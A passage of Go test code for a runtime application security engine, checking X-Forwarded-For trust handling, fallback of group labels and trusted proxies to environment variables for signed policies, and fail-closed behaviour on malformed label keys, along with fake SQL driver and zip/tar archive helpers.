			{name: "malformed_prefix_ip", xff: malformedPrefix},
		}
		for _, tc := range cases {
			t.Run("unconfigured/"+tc.name, func(t *testing.T) {
				eng := newTestEngine(t, rasp.Config{
					AgentID:                  "e2e-r2b-unconf-" + tc.name,
					ServiceName:              "shop-api",
					AllowUnsignedLocalPolicy: true,
					InitialPolicyJSON:        allBlockedPolicy,
				})
				v, err := eng.CheckEntry(ctx, &raspctx.RequestScope{
					PeerIP:  "10.0.0.5",
					Method:  http.MethodGet,
					Path:    "/api/orders",
					Headers: []raspctx.HeaderKV{{Name: "X-Forwarded-For", Value: tc.xff}},
				})
				if err != nil {
					t.Fatalf("CheckEntry failed: %v", err)
				}
				if v.Action != raspctx.VerdictAllow || v.ShouldBlock() {
					t.Fatalf("expected ALLOW (Untrusted) without trusted_proxies, got %+v", v)
				}
				snap, err := eng.Health(ctx)
				if err != nil {
					t.Fatalf("Health failed: %v", err)
				}
				if snap.HealthState != "degraded" || snap.DegradeReason != "untrusted_xff_proxy_unconfigured" {
					t.Fatalf("expected degraded health with untrusted_xff_proxy_unconfigured, got %+v", snap)
				}
			})

			t.Run("trusted_proxy/"+tc.name, func(t *testing.T) {
				eng := newTestEngine(t, rasp.Config{
					AgentID:                  "e2e-r2b-trusted-" + tc.name,
					ServiceName:              "shop-api",
					TrustedProxies:           "10.0.0.0/8",
					AllowUnsignedLocalPolicy: true,
					InitialPolicyJSON:        allBlockedPolicy,
				})
				v, err := eng.CheckEntry(ctx, &raspctx.RequestScope{
					PeerIP:  "10.0.0.5",
					Method:  http.MethodGet,
					Path:    "/api/orders",
					Headers: []raspctx.HeaderKV{{Name: "X-Forwarded-For", Value: tc.xff}},
				})
				if err != nil {
					t.Fatalf("CheckEntry failed: %v", err)
				}
				if v.Action != raspctx.VerdictAllow || v.ShouldBlock() {
					t.Fatalf("expected ALLOW (Untrusted) with trusted_proxies, got %+v", v)
				}
			})
		}
	})

	// 3. R2B-LOW-01: Empty Labels["group"] falls back to Config.Group / XDR_GROUP (verified via
	//    "group:canary" DSSE policy), whitespace TrustedProxies falls back to XDR_TRUSTED_PROXIES,
	//    and duplicate/dirty group keys still fail closed.
	t.Run("empty_group_label_falls_back_to_group_and_env", func(t *testing.T) {
		seed := bytes.Repeat([]byte{0x62}, ed25519.SeedSize)
		priv := ed25519.NewKeyFromSeed(seed)
		pub := priv.Public().(ed25519.PublicKey)
		trustJSON, _ := json.Marshal(map[string]any{
			"policy_signer": map[string]any{
				"pubkey":              hex.EncodeToString(pub),
				"key_epoch":           1,
				"min_valid_key_epoch": 1,
			},
		})
		canaryPolicy := signScopedDSSEPolicy(t, priv, "group:canary", 2, `{"version":2,"mode":"enforcing"}`)
		defaultPolicy := signScopedDSSEPolicy(t, priv, "group:default", 2, `{"version":2,"mode":"enforcing"}`)

		// (a) Config{Labels: {"group": ""}, Group: "canary"} resolves to "canary".
		callerLabels := map[string]string{"group": "", "env": "prod"}
		engCfgGroup := newTestEngine(t, rasp.Config{
			AgentID:        "r2b-low01-cfg-group",
			ServiceName:    "checkout-svc",
			TrustStateJSON: string(trustJSON),
			Labels:         callerLabels,
			Group:          "canary",
		})
		if callerLabels["group"] != "" {
			t.Fatalf("caller Labels map was mutated: %+v", callerLabels)
		}
		if err := engCfgGroup.ApplyPolicyDSSE(ctx, defaultPolicy, nil); err == nil {
			t.Fatalf("expected group:default policy to be rejected when resolved group is canary")
		}
		if err := engCfgGroup.ApplyPolicyDSSE(ctx, canaryPolicy, nil); err != nil {
			t.Fatalf("expected group:canary policy to succeed for empty Labels[group] + Config.Group, got: %v", err)
		}

		// (b) XDR_GROUP=canary with empty Labels["group"] (and uppercase Labels["GROUP"]) resolves to "canary",
		//     and whitespace TrustedProxies falls back to XDR_TRUSTED_PROXIES.
		t.Setenv("XDR_GROUP", "canary")
		t.Setenv("XDR_TRUSTED_PROXIES", "10.0.0.0/8")

		for _, key := range []string{"group", "GROUP"} {
			engEnv := newTestEngine(t, rasp.Config{
				AgentID:        "r2b-low01-env-" + key,
				ServiceName:    "checkout-svc",
				TrustStateJSON: string(trustJSON),
				TrustedProxies: "   \t ",
				Labels:         map[string]string{key: ""},
			})
			if err := engEnv.ApplyPolicyDSSE(ctx, defaultPolicy, nil); err == nil {
				t.Fatalf("key=%q: expected group:default policy to be rejected", key)
			}
			canaryBlockPolicy := signScopedDSSEPolicy(t, priv, "group:canary", 2, `{"version":2,"mode":"compatible","blocked_client_cidrs":["198.51.100.0/24"]}`)
			if err := engEnv.ApplyPolicyDSSE(ctx, canaryBlockPolicy, nil); err != nil {
				t.Fatalf("key=%q: expected group:canary policy to succeed via XDR_GROUP, got: %v", key, err)
			}
			v, err := engEnv.CheckEntry(ctx, &raspctx.RequestScope{
				PeerIP:  "10.0.0.1",
				Headers: []raspctx.HeaderKV{{Name: "X-Forwarded-For", Value: "198.51.100.42"}},
			})
			if err != nil {
				t.Fatalf("key=%q: CheckEntry failed: %v", key, err)
			}
			if !v.ShouldBlock() || v.RuleID != "appsec.client_ip_blocked" {
				t.Fatalf("key=%q: expected whitespace TrustedProxies to fall back to XDR_TRUSTED_PROXIES and block, got %+v", key, v)
			}
		}

		// (c) Duplicate case variants or dirty keys MUST still fail closed in Rust.
		if engDup, err := rasp.New(ctx, rasp.Config{
			ServiceName: "r2b-low01-dup",
			Labels:      map[string]string{"group": "", "GROUP": ""},
			Group:       "canary",
		}); err == nil {
			_ = engDup.Close(ctx)
			t.Fatalf("expected duplicate group/GROUP keys to fail closed")
		}
		if engDirty, err := rasp.New(ctx, rasp.Config{
			ServiceName: "r2b-low01-dirty",
			Labels:      map[string]string{" group ": ""},
			Group:       "canary",
		}); err == nil {
			_ = engDirty.Close(ctx)
			t.Fatalf("expected dirty whitespace group key to fail closed")
		}
	})
}

// --- Test Helpers: Minimal In-Memory database/sql/driver & Archive Builders ---

type fakeSQLDriver struct {
	execCount atomic.Int32
}

func (d *fakeSQLDriver) Open(string) (driver.Conn, error) {
	return &fakeSQLConn{drv: d}, nil
}

type fakeSQLConnector struct {
	drv *fakeSQLDriver
}

func (c *fakeSQLConnector) Connect(context.Context) (driver.Conn, error) {
	return &fakeSQLConn{drv: c.drv}, nil
}

func (c *fakeSQLConnector) Driver() driver.Driver {
	return c.drv
}

type fakeSQLConn struct {
	drv *fakeSQLDriver
}

func (c *fakeSQLConn) Prepare(string) (driver.Stmt, error) { return &fakeSQLStmt{drv: c.drv}, nil }
func (c *fakeSQLConn) Close() error                        { return nil }
func (c *fakeSQLConn) Begin() (driver.Tx, error)           { return nil, errors.New("no tx") }
func (c *fakeSQLConn) QueryContext(context.Context, string, []driver.NamedValue) (driver.Rows, error) {
	c.drv.execCount.Add(1)
	return &fakeSQLRows{}, nil
}

type fakeSQLStmt struct {
	drv *fakeSQLDriver
}

func (s *fakeSQLStmt) Close() error  { return nil }
func (s *fakeSQLStmt) NumInput() int { return -1 }
func (s *fakeSQLStmt) Exec([]driver.Value) (driver.Result, error) {
	s.drv.execCount.Add(1)
	return driver.RowsAffected(1), nil
}
func (s *fakeSQLStmt) Query([]driver.Value) (driver.Rows, error) {
	s.drv.execCount.Add(1)
	return &fakeSQLRows{}, nil
}

type fakeSQLRows struct{}

func (r *fakeSQLRows) Columns() []string         { return []string{"id"} }
func (r *fakeSQLRows) Close() error              { return nil }
func (r *fakeSQLRows) Next([]driver.Value) error { return io.EOF }

type zipEntry struct {
	name string
	body string
	mode os.FileMode
}

func buildZipFile(t *testing.T, entries []zipEntry) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "test.zip")
	f, err := os.Create(path)
	if err != nil {
		t.Fatalf("create zip: %v", err)
	}
	zw := zip.NewWriter(f)
	for _, e := range entries {
		hdr := &zip.FileHeader{
			Name:   e.name,
			Method: zip.Deflate,
		}
		hdr.SetMode(e.mode)
		w, err := zw.CreateHeader(hdr)
		if err != nil {
			t.Fatalf("zip create header %q: %v", e.name, err)
		}
		if _, err := io.WriteString(w, e.body); err != nil {
			t.Fatalf("zip write %q: %v", e.name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip writer: %v", err)
	}
	if err := f.Close(); err != nil {
		t.Fatalf("close zip file: %v", err)
	}
	return path
}

type tarEntry struct {
	name     string
	body     string
	linkname string
	typeflag byte
	mode     int64
}

func buildTarBytes(t *testing.T, entries []tarEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range entries {
		hdr := &tar.Header{
			Name:     e.name,
			Mode:     e.mode,
			Size:     int64(len(e.body)),
			Typeflag: e.typeflag,
			Linkname: e.linkname,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("tar write header %q: %v", e.name, err)
		}
		if len(e.body) > 0 {
			if _, err := io.WriteString(tw, e.body); err != nil {
				t.Fatalf("tar write body %q: %v", e.name, err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar writer: %v", err)
	}
	return buf.Bytes()
}
